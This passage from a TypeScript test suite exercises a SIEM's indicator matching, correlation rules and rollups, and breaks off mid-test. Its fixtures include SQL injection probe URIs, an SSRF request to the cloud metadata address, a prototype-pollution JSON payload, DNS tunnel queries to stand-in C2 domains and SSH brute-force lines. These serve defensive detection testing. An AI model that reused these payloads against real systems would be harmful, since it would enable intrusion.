        select case_id from public.edr_detections where hostname = 'api-edge-01.example.com'`;
      expect(linkedEdrRows.every((r) => r.case_id === promoted.case_id)).toBe(true);

      const [caseNote] = await db<{ body: string }[]>`
        select body from public.case_notes where case_id = ${promoted.case_id}::uuid`;
      expect(caseNote?.body).toContain('Temporary mitigation reminder');
      expect(caseNote?.body).toContain('Escalated from SIEM cross-layer attack story.');

      const audits = await auditRows(db);
      expect(audits.some((a) => a.capability === 'siem.story_promote' && a.outcome === 'ok')).toBe(
        true
      );
    }));

  describe('indicator matches', () => {
    const rule = 'siem:egress_or_dns_ioc_hit';
    const at = new Date(NOW.getTime() - 60_000).toISOString();
    const dnsLine = (name: string) =>
      `${at} [INFO] 198.51.100.53:54321 - 12345 "A IN ${name}. udp 80 false 512" NOERROR qr,rd,ra 61 0.0012s`;
    const wafRequest = (id: string, ip: string, status: number, action: string) => ({
      RayID: id,
      EdgeStartTimestamp: at,
      ClientIP: ip,
      ClientRequestHost: 'shop.northwind.example',
      ClientRequestMethod: 'GET',
      ClientRequestURI: '/catalog',
      EdgeResponseStatus: status,
      Action: action,
    });

    const withIndicators = (
      iocs: readonly { ioc_type: string; ioc_value: string; severity: string }[],
      run: (desk: {
        ingest: (records: unknown[]) => Promise<z.output<typeof siemIngestOutputSchema>>;
        stored: () => Promise<
          { severity: string; tags: string[]; attrs: Record<string, unknown>; raw_digest: string }[]
        >;
        cases: () => Promise<{ severity: string; evidence: { group_keys: string[] }[] }[]>;
        highCrit: () => Promise<number>;
      }) => Promise<void>
    ) =>
      withRuntimeTestDb(async (db) => {
        const adminId = await insertAccount(db, { role: 'admin' });
        const ctx = ctxFor(
          db,
          { kind: 'account', id: adminId, scopes: ['read', 'triage', 'run', 'admin'] },
          NOW
        );
        for (const ioc of iocs) {
          await invokeWith(siemCapabilities, ctx, 'siem.ioc_upsert', {
            ...ioc,
            confidence: 95,
            source: 'northwind-feed',
          });
        }
        await run({
          ingest: async (records) =>
            siemIngestOutputSchema.parse(
              await invokeWith(siemCapabilities, ctx, 'siem.ingest', { format: 'auto', records })
            ),
          stored: () => db`
            select severity, tags, attrs, raw_digest from siem_events order by id`,
          cases: () => db`
            select severity, evidence from cases
            where evidence @> ${db.json([{ kind: 'siem_rule', rule_key: rule }])}`,
          highCrit: async () => {
            const [row] = await db<{ n: number }[]>`
              select coalesce(sum(high_crit_count), 0)::int as n from siem_rollups_hourly`;
            return row!.n;
          },
        });
      });

    it('opens a case when an event matches a critical indicator', () =>
      withIndicators(
        [{ ioc_type: 'domain', ioc_value: 'c2.example.net', severity: 'critical' }],
        async (desk) => {
          const line = dnsLine('beacon.c2.example.net');
          const plain = parseSiemBatch([line]).events[0]!;
          expect(plain.severity).toBe('info');

          const first = await desk.ingest([line]);
          expect(first.inserted).toBe(1);
          expect(first.ioc_hits).toBe(1);
          expect(first.rule_hits).toBeGreaterThanOrEqual(1);
          const [row] = await desk.stored();
          expect(row!.severity).toBe('critical');
          expect(row!.tags).toEqual([...plain.tags, 'ioc_hit']);
          expect(row!.raw_digest).toBe(plain.raw_digest);
          expect(row!.attrs).toMatchObject({
            qname: 'beacon.c2.example.net',
            ioc_matches: [
              {
                type: 'domain',
                value: 'c2.example.net',
                source: 'northwind-feed',
                severity: 'critical',
              },
            ],
          });
          expect(await desk.cases()).toHaveLength(1);
          expect(await desk.highCrit()).toBe(1);

          const again = await desk.ingest([line]);
          expect(again).toMatchObject({ inserted: 0, duplicates: 1, ioc_hits: 0, rule_hits: 0 });
          expect(await desk.stored()).toHaveLength(1);
          expect(await desk.cases()).toHaveLength(1);
          expect(await desk.highCrit()).toBe(1);
        }
      ));

    it('opens a case for a connection to a listed address and for a cloud call from one', () =>
      withIndicators(
        [{ ioc_type: 'ip', ioc_value: '203.0.113.66', severity: 'high' }],
        async (desk) => {
          const res = await desk.ingest([
            {
              time: at,
              class_uid: 4001,
              category_uid: 4,
              activity_id: 1,
              severity_id: 1,
              status_id: 1,
              src_endpoint: { ip: '198.51.100.20', hostname: 'app-1.northwind.example' },
              dst_endpoint: { ip: '203.0.113.66' },
            },
            {
              eventTime: at,
              eventSource: 'sts.amazonaws.com',
              eventName: 'GetCallerIdentity',
              awsRegion: 'us-east-1',
              sourceIPAddress: '203.0.113.66',
              userIdentity: { arn: 'arn:aws:iam::111122223333:user/northwind-deploy' },
            },
          ]);
          expect(res).toMatchObject({ inserted: 2, ioc_hits: 2, rule_hits: 2 });
          for (const row of await desk.stored()) {
            expect(row.severity).toBe('high');
            expect(row.tags).toContain('ioc_hit');
          }
          const cases = await desk.cases();
          expect(cases).toHaveLength(1);
          expect(cases[0]!.evidence[0]!.group_keys).toHaveLength(2);
        }
      ));

    it('stores a blocked request from a listed address without a case', () =>
      withIndicators(
        [
          { ioc_type: 'cidr', ioc_value: '203.0.113.0/24', severity: 'critical' },
          { ioc_type: 'user_agent', ioc_value: 'examplescan/1.0', severity: 'critical' },
        ],
        async (desk) => {
          const records = Array.from({ length: 30 }, (_, i) =>
            wafRequest(`ray-${i}`, `203.0.113.${i + 1}`, 403, 'block')
          );
          const res = await desk.ingest([
            ...records,
            {
              ...wafRequest('ray-agent', '198.51.100.9', 403, 'block'),
              ClientRequestUserAgent: 'examplescan/1.0',
            },
          ]);
          expect(res).toMatchObject({ inserted: 31, ioc_hits: 31, rule_hits: 0 });
          for (const row of await desk.stored()) {
            expect(row.severity).toBe('medium');
            expect(row.tags).toContain('ioc_hit_inbound');
            expect(row.tags).not.toContain('ioc_hit');
          }
          expect(await desk.cases()).toHaveLength(0);
        }
      ));

    it('opens no case for listed scanners that a site answered, and still one for a DNS match', () =>
      withIndicators(
        [
          { ioc_type: 'cidr', ioc_value: '203.0.113.0/24', severity: 'high' },
          { ioc_type: 'domain', ioc_value: 'c2.example.net', severity: 'critical' },
        ],
        async (desk) => {
          const scanners = Array.from({ length: 60 }, (_, i) =>
            wafRequest(`ray-${i}`, `203.0.113.${i + 1}`, i % 2 ? 404 : 200, 'allow')
          );
          const forged = {
            ...wafRequest('ray-host', '198.51.100.77', 200, 'allow'),
            ClientRequestHost: 'c2.example.net',
          };
          expect(await desk.ingest([...scanners, forged])).toMatchObject({
            ioc_hits: 61,
            rule_hits: 0,
          });
          expect(await desk.cases()).toHaveLength(0);

          expect(await desk.ingest([dnsLine('beacon.c2.example.net')])).toMatchObject({
            ioc_hits: 1,
            rule_hits: 1,
          });
          expect((await desk.cases()).map((row) => row.evidence[0]!.group_keys)).toEqual([
            ['198.51.100.53'],
          ]);
        }
      ));

    it('tags a low or medium indicator match without a case, even on a severe event', () =>
      withIndicators(
        [
          { ioc_type: 'domain', ioc_value: 'ads.example.net', severity: 'low' },
          { ioc_type: 'domain', ioc_value: 'bad.example', severity: 'medium' },
        ],
        async (desk) => {
          const res = await desk.ingest([
            dnsLine('cdn.ads.example.net'),
            dnsLine('mzxw6ytboi2ge3dfoj2xi4t.kjsdf9823lkjdf09823.tun.bad.example'),
          ]);
          expect(res).toMatchObject({ inserted: 2, ioc_hits: 2, rule_hits: 0 });
          const [low, tunnel] = await desk.stored();
          expect(low!.severity).toBe('low');
          expect(low!.tags).toContain('ioc_hit');
          expect(tunnel!.severity).toBe('high');
          expect(tunnel!.tags).toContain('ioc_hit');
          expect(await desk.cases()).toHaveLength(0);
        }
      ));
  });

  it('opens another case for a new actor once the first is full, at most hourly', () =>
    withRuntimeTestDb(async (db) => {
      const adminId = await insertAccount(db, { role: 'admin' });
      const grantAt = async (minutes: number, names: readonly string[]) => {
        const now = new Date(NOW.getTime() + minutes * 60_000);
        await invokeWith(
          siemCapabilities,
          ctxFor(db, { kind: 'account', id: adminId, scopes: ['read', 'run', 'admin'] }, now),
          'siem.ingest',
          {
            format: 'k8s_audit',
            records: names.map((name) => ({
              apiVersion: 'audit.k8s.io/v1',
              kind: 'Event',
              auditID: `${name}-${minutes}`,
              requestReceivedTimestamp: new Date(now.getTime() - 60_000).toISOString(),
              verb: 'create',
              user: { username: `system:serviceaccount:demo:${name}` },
              sourceIPs: ['10.0.2.50'],
              objectRef: { resource: 'clusterrolebindings', name: `cluster-admin-${name}` },
              responseStatus: { code: 201 },
            })),
          }
        );
        const cases = await db<{ size: number }[]>`
          select jsonb_array_length(evidence->0->'group_keys') as size
          from cases where status = 'open' order by opened_at`;
        return cases.map((row) => row.size);
      };
      expect(await grantAt(0, ['first'])).toEqual([1]);
      expect(
        await grantAt(
          5,
          Array.from({ length: 60 }, (_, i) => `service-${i}`)
        )
      ).toEqual([50]);
      expect(await grantAt(10, ['late'])).toEqual([50]);
      expect(await grantAt(90, ['late'])).toEqual([50, 1]);
      expect(await grantAt(95, ['later'])).toEqual([50, 2]);
    }));

  it('opens another case for what no longer fits in an older one, at most hourly', () =>
    withRuntimeTestDb(async (db) => {
      const adminId = await insertAccount(db, { role: 'admin' });
      const grantAt = async (minutes: number, prefix: string, count: number) => {
        const now = new Date(NOW.getTime() + minutes * 60_000);
        await invokeWith(
          siemCapabilities,
          ctxFor(db, { kind: 'account', id: adminId, scopes: ['read', 'run', 'admin'] }, now),
          'siem.ingest',
          {
            format: 'k8s_audit',
            records: Array.from({ length: count }, (_, i) => ({
              apiVersion: 'audit.k8s.io/v1',
              kind: 'Event',
              auditID: `${prefix}-${i}`,
              requestReceivedTimestamp: new Date(now.getTime() - 60_000).toISOString(),
              verb: 'create',
              user: { username: `system:serviceaccount:demo:${prefix}-${i}` },
              sourceIPs: ['10.0.2.50'],
              objectRef: { resource: 'clusterrolebindings', name: `cluster-admin-${prefix}-${i}` },
              responseStatus: { code: 201 },
            })),
          }
        );
        const cases = await db<{ keys: string[] }[]>`
          select evidence->0->'group_keys' as keys
          from cases where status = 'open' order by opened_at`;
        expect(new Set(cases.flatMap((row) => row.keys)).size).toBe(
          cases.reduce((sum, row) => sum + row.keys.length, 0)
        );
        return cases.map((row) => row.keys.length);
      };
      expect(await grantAt(0, 'first', 40)).toEqual([40]);
      expect(await grantAt(90, 'second', 70)).toEqual([50, 50]);
      const notes = await db<{ body: string }[]>`
        select n.body from case_notes n join cases c on c.id = n.case_id
        order by c.opened_at, n.created_at`;
      expect(notes.map((note) => note.body.split('\n').length - 1)).toEqual([40, 10, 50]);
      // The second case is still young, so the hourly limit holds.
      expect(await grantAt(100, 'third', 5)).toEqual([50, 50]);
      expect(await grantAt(151, 'fourth', 5)).toEqual([50, 50, 5]);
    }));

  describe('a built-in rule that this release narrows', () => {
    const at = (seconds: number) =>
      new Date(NOW.getTime() - 60_000 + seconds * 1_000).toISOString();
    const narrowed = [
      {
        rule_key: 'siem:distributed_waf_idp_brute_force',
        // Ten people who each mistype their AWS password once.
        records: Array.from({ length: 10 }, (_, i) => ({
          eventTime: at(i),
          eventSource: 'signin.amazonaws.com',
          eventName: 'ConsoleLogin',
          awsRegion: 'us-east-1',
          sourceIPAddress: `198.51.100.${i + 1}`,
          userIdentity: { type: 'IAMUser', accountId: '111122223333', userName: `person-${i}` },
          errorMessage: 'Failed authentication',
          responseElements: { ConsoleLogin: 'Failure' },
        })),
        earlier: {
          title: 'Distributed brute force across multiple source IPs',
          description:
            'Detects denied or failed authentication requests targeting the same host from 5 or more distinct source IPs within 10 minutes.',
          severity: 'high',
          mitre_techniques: ['T1110.004'],
          definition: {
            mode: 'threshold',
            where: [
              { field: 'outcome', in: ['denied', 'failure', 'blocked'] },
              { field: 'tags', in: ['auth_endpoint', 'auth', 'auth_failure'] },
            ],
            group_by: ['host'],
            window_seconds: 600,
            threshold: 10,
            distinct_field: 'src_ip',
            distinct_threshold: 5,
          },
        },
      },
      {
        rule_key: 'siem:egress_or_dns_ioc_hit',
        // A severe event that only matches a medium indicator.
        records: [
          `${at(0)} [INFO] 198.51.100.53:54321 - 12345 "A IN mzxw6ytboi2ge3dfoj2xi4t.kjsdf9823lkjdf09823.tun.bad.example. udp 80 false 512" NOERROR qr,rd,ra 61 0.0012s`,
        ],
        earlier: {
          title: 'High-confidence DNS or network egress IOC match',
          description:
            'Detects high or critical severity DNS or outbound network events tagged with threat intelligence hits.',
          severity: 'high',
          mitre_techniques: ['T1071'],
          definition: {
            mode: 'single',
            where: [
              { field: 'tags', in: ['ioc_hit', 'threat_intel', 'dns_c2', 'egress_blocked'] },
              { field: 'severity', in: ['high', 'critical'] },
            ],
          },
        },
      },
    ];

    it.each(
      narrowed.flatMap((rule) => [
        { ...rule, state: 'unchanged, stored without a base', base: false, edit: {}, hits: 0 },
        { ...rule, state: 'unchanged', base: true, edit: {}, hits: 0 },
        { ...rule, state: 'edited', base: true, edit: { severity: 'medium' }, hits: 1 },
      ])
    )('$rule_key, $state: $hits matches', ({ rule_key, records, earlier, base, edit, hits }) =>
      withRuntimeTestDb(async (db) => {
        const adminId = await insertAccount(db, { role: 'admin' });
        const ctx = ctxFor(
          db,
          { kind: 'account', id: adminId, scopes: ['read', 'triage', 'run', 'admin'] },
          NOW
        );
        await invokeWith(siemCapabilities, ctx, 'siem.ioc_upsert', {
          ioc_type: 'domain',
          ioc_value: 'bad.example',
          severity: 'medium',
          confidence: 95,
          source: 'northwind-feed',
        });
        const stored = { ...earlier, ...edit };
        await db`
          insert into siem_correlation_rules (
            rule_key, title, description, severity, enabled, builtin, definition,
            mitre_techniques, builtin_base
          )
          values (
            ${rule_key}, ${stored.title}, ${stored.description}, ${stored.severity}, true, true,
            ${db.json(stored.definition)}, ${stored.mitre_techniques}::text[],
            ${base ? db.json(earlier) : null}
          )`;

        const res = siemIngestOutputSchema.parse(
          await invokeWith(siemCapabilities, ctx, 'siem.ingest', { format: 'auto', records })
        );
        expect(res).toMatchObject({ inserted: records.length, rule_hits: hits });

        const { items } = z
          .object({ items: z.array(siemRuleViewSchema) })
          .parse(await invokeWith(siemCapabilities, ctx, 'siem.rules_list', {}));
        const shown = JSON.parse(
          items.find((item) => item.rule_key === rule_key)!.definition.text
        ) as unknown;
        const shipped = BUILTIN_SIEM_RULES.find((rule) => rule.rule_key === rule_key)!;
        expect(shown).toEqual(
          hits > 0 ? earlier.definition : JSON.parse(JSON.stringify(shipped.definition))
        );
      })
    );
  });

  it('stores a syslog line from late December under the year it was written', () =>
    withRuntimeTestDb(async (db) => {
      const adminId = await insertAccount(db, { role: 'admin' });
      const receivedAt = new Date('2027-01-01T00:02:00.000Z');
      const ctx = ctxFor(
        db,
        { kind: 'account', id: adminId, scopes: ['read', 'run', 'admin'] },
        receivedAt
      );
      const res = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, ctx, 'siem.ingest', {
          format: 'auto',
          records: [
            '<38>Dec 31 23:59:58 app-1 sshd[812]: Failed password for root from 203.0.113.7 port 51234 ssh2',
            '2026-12-31T23:59:59.500000+00:00 app-2 sshd[812]: Failed password for root from 203.0.113.7 port 51234 ssh2',
          ],
        })
      );
      expect(res).toMatchObject({ inserted: 2, rejected: 0 });
      const rows = await db<{ observed_at: Date }[]>`
        select observed_at from siem_events order by observed_at`;
      expect(rows.map((row) => row.observed_at.toISOString())).toEqual([
        '2026-12-31T23:59:58.000Z',
        '2026-12-31T23:59:59.500Z',
      ]);
    }));

  it('strips __proto__, constructor, and prototype keys in sanitizeSiemJsonObject without prototype pollution', () => {
    const hostile = JSON.parse(
      '{"__proto__":{"polluted":true},"constructor":{"bad":1},"prototype":{"bad":2},"__pro\\u0000to__":{"Sneaky":1},"nested":{"__proto__":{"deep":true},"ok":"yes"},"safe":"value"}'
    ) as Record<string, unknown>;
    const cleaned = sanitizeSiemJsonObject(hostile);
    expect(Object.getPrototypeOf(cleaned)).toBe(Object.prototype);
    expect(Object.keys(cleaned)).toEqual(['nested', 'safe']);
    expect(cleaned.safe).toBe('value');
    expect(Object.keys(cleaned.nested as Record<string, unknown>)).toEqual(['ok']);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(({} as Record<string, unknown>).deep).toBeUndefined();
  });

  it('recomputes exact distinct_hosts, distinct_actors, and distinct_src_ips across overlapping multi-batch rollups', () =>
    withRuntimeTestDb(async (db) => {
      const runCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000061', ['run']), NOW);
      const baseHour = new Date(Math.floor(NOW.getTime() / 3_600_000) * 3_600_000);
      const t = (sec: number) => new Date(baseHour.getTime() + sec * 1000).toISOString();

      const mkWaf = (sec: number, host: string, actor: string, ip: string, ray: string) => ({
        RayID: ray,
        EdgeStartTimestamp: t(sec),
        ClientIP: ip,
        ClientRequestHost: host,
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/items',
        EdgeResponseStatus: 200,
        ClientRequestUserAgent: 'NorthwindClient/1.0',
        ClientRequestUser: actor,
      });

      const mkScm = (sec: number, host: string, actor: string, ip: string, action: string) => ({
        '@timestamp': t(sec),
        action,
        actor,
        org: host,
        repo: `${host}/repo`,
        actor_ip: ip,
      });

      // Batch 1: 2 hosts, 1 actor, 2 src_ips
      await invokeWith(siemCapabilities, runCtx, 'siem.ingest', {
        format: 'scm_audit',
        source_name: 'overlap-rollup-src',
        records: [
          mkScm(10, 'host-1', 'alice', '203.0.113.1', 'repo.access'),
          mkScm(20, 'host-2', 'alice', '203.0.113.2', 'repo.access'),
        ],
      });

      // Batch 2 (same hour & source): overlaps host-2, adds actor bob and src_ip .3
      await invokeWith(siemCapabilities, runCtx, 'siem.ingest', {
        format: 'scm_audit',
        source_name: 'overlap-rollup-src',
        records: [mkScm(30, 'host-2', 'bob', '203.0.113.3', 'repo.access')],
      });

      // Batch 3: overlaps HOST-1 (different case) and BOB, adds src_ip .4
      await invokeWith(siemCapabilities, runCtx, 'siem.ingest', {
        format: 'scm_audit',
        source_name: 'overlap-rollup-src',
        records: [mkScm(40, 'HOST-1', 'BOB', '203.0.113.4', 'repo.access')],
      });

      // Sanity check WAF ingestion in same hour stays isolated by source_type
      await invokeWith(siemCapabilities, runCtx, 'siem.ingest', {
        format: 'waf_http',
        source_name: 'overlap-rollup-src',
        records: [mkWaf(50, 'edge-1.example.com', 'carol', '198.51.100.1', 'ray-overlap-1')],
      });

      const [scmRollup] = await db<
        {
          event_count: string;
          distinct_hosts: number;
          distinct_actors: number;
          distinct_src_ips: number;
        }[]
      >`
        select event_count::text as event_count, distinct_hosts, distinct_actors, distinct_src_ips
        from public.siem_rollups_hourly
        where bucket_start = ${baseHour}
          and source_type = 'scm_audit'
          and source_name = 'overlap-rollup-src'`;
      expect(scmRollup).toEqual({
        event_count: '4',
        distinct_hosts: 2,
        distinct_actors: 2,
        distinct_src_ips: 4,
      });
    }));

  it('evaluates SIEM threshold and sequence rules across split ingestion batches without double-counting retries', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000062', ['read']), NOW);

      // Save a custom split-batch threshold rule (threshold = 3 within 300s per src_ip).
      await invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
        rule_key: 'custom:split_waf_burst',
        title: 'Split-batch WAF burst per source IP',
        description: 'Fires when 3 WAF blocks occur for the same src_ip within 5 minutes.',
        severity: 'high',
        enabled: true,
        mitre_techniques: ['T1190'],
        definition: {
          mode: 'threshold',
          group_by: ['src_ip'],
          window_seconds: 300,
          threshold: 3,
          where: [
            { field: 'source_type', equals: 'waf_http' },
            { field: 'waf_rule_id', equals: 'waf-split-burst' },
          ],
        },
      });

      const makeWafBlock = (offsetSec: number, rayId: string) => ({
        RayID: rayId,
        EdgeStartTimestamp: new Date(NOW.getTime() - offsetSec * 1000).toISOString(),
        ClientIP: '198.51.100.77',
        ClientRequestHost: 'burst-edge.example.com',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/login',
        EdgeResponseStatus: 403,
        FirewallMatchesActions: ['block'],
        FirewallMatchesRuleIDs: ['waf-split-burst'],
      });

      // Threshold Batch 1: 2 events (below threshold 3) -> 0 rule hits.
      const th1 = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'waf_http',
          source_name: 'split-waf',
          records: [makeWafBlock(120, 'ray-th-1'), makeWafBlock(90, 'ray-th-2')],
        })
      );
      expect(th1.inserted).toBe(2);
      expect(th1.rule_hits).toBe(0);

      // Threshold Batch 2: 3rd event arrives separately -> crosses threshold across batches!
      const th2Event = makeWafBlock(60, 'ray-th-3');
      const th2 = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'waf_http',
          source_name: 'split-waf',
          records: [th2Event],
        })
      );
      expect(th2.inserted).toBe(1);
      expect(th2.rule_hits).toBe(1);

      // Replaying Batch 2 reports duplicate and MUST NOT re-fire or double-count.
      const th2Replay = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'waf_http',
          source_name: 'split-waf',
          records: [th2Event],
        })
      );
      expect(th2Replay.inserted).toBe(0);
      expect(th2Replay.duplicates).toBe(1);
      expect(th2Replay.rule_hits).toBe(0);

      // A 4th event in the exact same already-fired threshold window MUST NOT double-count.
      const th4 = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'waf_http',
          source_name: 'split-waf',
          records: [makeWafBlock(45, 'ray-th-4')],
        })
      );
      expect(th4.inserted).toBe(1);
      expect(th4.rule_hits).toBe(0);

      // Built-in sequence rule (siem:cloudtrail_iam_escalation_and_trail_stop) split across 2 batches:
      const actorArn = 'arn:aws:iam::111122223333:user/split-seq-actor';
      const seqStep1 = {
        eventTime: new Date(NOW.getTime() - 180_000).toISOString(),
        eventSource: 'iam.amazonaws.com',
        eventName: 'CreateAccessKey',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.81',
        userIdentity: { arn: actorArn },
      };
      const seqStep2 = {
        eventTime: new Date(NOW.getTime() - 60_000).toISOString(),
        eventSource: 'cloudtrail.amazonaws.com',
        eventName: 'StopLogging',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.81',
        userIdentity: { arn: actorArn },
      };

      const seqRes1 = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'cloud_audit',
          records: [seqStep1],
        })
      );
      expect(seqRes1.inserted).toBe(1);
      expect(seqRes1.rule_hits).toBe(0);

      const seqRes2 = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'cloud_audit',
          records: [seqStep2],
        })
      );
      expect(seqRes2.inserted).toBe(1);
      expect(seqRes2.rule_hits).toBeGreaterThanOrEqual(1);

      // Replaying Step 2 alongside an unrelated event MUST NOT re-fire the sequence rule.
      const seqReplay = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'cloud_audit',
          records: [
            seqStep2,
            {
              eventTime: new Date(NOW.getTime() - 30_000).toISOString(),
              eventSource: 's3.amazonaws.com',
              eventName: 'ListBuckets',
              awsRegion: 'us-east-1',
              sourceIPAddress: '203.0.113.82',
              userIdentity: { arn: 'arn:aws:iam::111122223333:user/unrelated-reader' },
            },
          ],
        })
      );
      expect(seqReplay.inserted).toBe(1);
      expect(seqReplay.duplicates).toBe(1);
      expect(seqReplay.rule_hits).toBe(0);

      const rulesList = z
        .object({
          items: z.array(siemRuleViewSchema),
          builtin_count: z.int(),
          custom_count: z.int(),
          enabled_count: z.int(),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.rules_list', {}));
      expect(rulesList.items.find((r) => r.rule_key === 'custom:split_waf_burst')?.hits_24h).toBe(
        1
      );
      expect(
        rulesList.items.find((r) => r.rule_key === 'siem:cloudtrail_iam_escalation_and_trail_stop')
          ?.hits_24h
      ).toBe(1);
    }));

  describe('when other events from the same host or account are in between', () => {
    const at = (secondsAgo: number) => new Date(NOW.getTime() - secondsAgo * 1000).toISOString();
    const ingestAs = (db: Parameters<typeof ctxFor>[0]) => {
      const ctx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000071', ['run']), NOW);
      return async (format: string, records: unknown[]) =>
        siemIngestOutputSchema.parse(
          await invokeWith(siemCapabilities, ctx, 'siem.ingest', { format, records })
        ).rule_hits;
    };
    const ruleHits = (db: Parameters<typeof ctxFor>[0], key: string) =>
      db<{ hits_24h: number }[]>`
        select hits_24h from public.siem_correlation_rules where rule_key = ${key}`;
    const k8s = (secondsAgo: number, resource: string, name: string, id: string) => ({
      apiVersion: 'audit.k8s.io/v1',
      kind: 'Event',
      auditID: id,
      requestReceivedTimestamp: at(secondsAgo),
      verb: 'get',
      user: { username: 'system:serviceaccount:demo:ledger-sync' },
      sourceIPs: ['10.0.2.50'],
      objectRef: { resource, namespace: 'demo', name, apiVersion: 'v1' },
      responseStatus: { code: 200 },
    });
    const web = (secondsAgo: number, uri: string, status: number, ray: string) => ({
      RayID: ray,
      EdgeStartTimestamp: at(secondsAgo),
      ClientIP: '198.51.100.77',
      ClientRequestHost: 'shop.example.com',
      ClientRequestMethod: 'GET',
      ClientRequestURI: uri,
      EdgeResponseStatus: status,
    });
    const BUSY = 5_100;

    it('still counts the earlier events of a threshold rule', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        expect(
          await ingest(
            'k8s_audit',
            ['a', 'b', 'c'].map((name) => k8s(200, 'secrets', name, `early-${name}`))
          )
        ).toBe(0);
        expect(
          await ingest(
            'k8s_audit',
            Array.from({ length: BUSY }, (_, i) => k8s(100, 'pods', `web-${i}`, `busy-${i}`))
          )
        ).toBe(0);
        expect(
          await ingest(
            'k8s_audit',
            ['d', 'e'].map((name) => k8s(20, 'secrets', name, `late-${name}`))
          )
        ).toBe(1);
        expect(await ruleHits(db, 'siem:k8s_bulk_secret_enumeration')).toEqual([{ hits_24h: 1 }]);
      }));

    it('still sees the first step of a sequence rule', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const probe = (i: number) =>
          web(200 + i, `/item?id=${i}%20union%20select%20name`, 200, `probe-${i}`);
        await ingest('waf_http', [1, 2, 3].map(probe));
        await ingest(
          'waf_http',
          Array.from({ length: BUSY }, (_, i) => web(100, `/page/${i}`, 200, `busy-${i}`))
        );
        expect(await ruleHits(db, 'siem:waf_probe_to_origin_5xx')).toEqual([]);
        await ingest(
          'waf_http',
          [1, 2, 3].map((i) => web(20 + i, '/checkout', 503, `error-${i}`))
        );
        expect(await ruleHits(db, 'siem:waf_probe_to_origin_5xx')).toEqual([{ hits_24h: 1 }]);
      }));

    it('still counts earlier events of the last step, and of steps with alternatives', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const probe = (i: number) =>
          web(220 + i, `/?q=${i}%20union%20select%20a`, 200, `probe-${i}`);
        const metadata = web(220, '/fetch?url=http://169.254.169.254/latest', 200, 'metadata');
        await ingest('waf_http', [...[1, 2, 3].map(probe), metadata]);
        await ingest('waf_http', [web(150, '/a', 503, 'error-1'), web(149, '/b', 502, 'error-2')]);
        await ingest(
          'waf_http',
          Array.from({ length: BUSY }, (_, i) => web(100, `/page/${i}`, 200, `busy-${i}`))
        );
        await ingest('waf_http', [web(20, '/c', 500, 'error-3')]);
        await ingest('cloud_audit', [
          {
            eventTime: at(10),
            eventSource: 'sts.amazonaws.com',
            eventName: 'AssumeRole',
            sourceIPAddress: '198.51.100.77',
            userIdentity: { type: 'AssumedRole', arn: 'arn:aws:sts::000000000000:role/demo' },
          },
        ]);
        expect(await ruleHits(db, 'siem:waf_probe_to_origin_5xx')).toEqual([{ hits_24h: 1 }]);
        expect(await ruleHits(db, 'siem:imds_ssrf_followed_by_cloud_iam_abuse')).toEqual([
          { hits_24h: 1 },
        ]);
      }));

    it('still counts earlier events that only their path tells apart', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const as = (secondsAgo: number, uri: string) => ({
          time_iso8601: at(secondsAgo),
          remote_addr: '198.51.100.77',
          remote_user: 'system:serviceaccount:demo:ledger-sync',
          host: 'tools.northwind.example',
          request_method: 'GET',
          request_uri: uri,
          status: 200,
        });
        await ingest(
          'waf_http',
          Array.from({ length: 5 }, (_, i) => as(200 + i, '/mcp/call'))
        );
        await ingest(
          'waf_http',
          Array.from({ length: BUSY }, (_, i) => as(100, `/health?${i}`))
        );
        await ingest('k8s_audit', [k8s(20, 'secrets', 'ledger-db', 'read')]);
        expect(await ruleHits(db, 'siem:mcp_tool_burst_and_secret_access')).toEqual([
          { hits_24h: 1 },
        ]);
      }));

    const ssh = (secondsAgo: number, accepted: boolean, user: string, ip: string, port: number) =>
      `<38>1 ${at(secondsAgo)} web-1.example.com sshd 1 - - ` +
      `${accepted ? 'Accepted' : 'Failed'} password for ${user} from ${ip} port ${port} ssh2`;
    const other = (i: number) => ssh(100 + (i % 100), false, 'bob', '203.0.113.9', 10_000 + i);

    it('counts each address in a batch on its own', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        const few = (secondsAgo: number) =>
          Array.from({ length: 6 }, (_, i) =>
            ssh(secondsAgo + i, false, 'alice', '198.51.100.10', 4_000 + secondsAgo + i)
          );
        expect(await ingest('syslog', few(250))).toBe(0);
        expect(
          await ingest(
            'syslog',
            Array.from({ length: BUSY }, (_, i) => other(i))
          )
        ).toBe(1);
        expect(await ingest('syslog', [...few(20), other(BUSY)])).toBe(1);
      }));

    it('matches each account in a batch on its own', () =>
      withRuntimeTestDb(async (db) => {
        const ingest = ingestAs(db);
        await ingest(
          'syslog',
          Array.from({ length: 12 }, (_, i) =>
            ssh(1_200 + i, false, 'alice', '198.51.100.10', 4_000 + i)
          )
        );
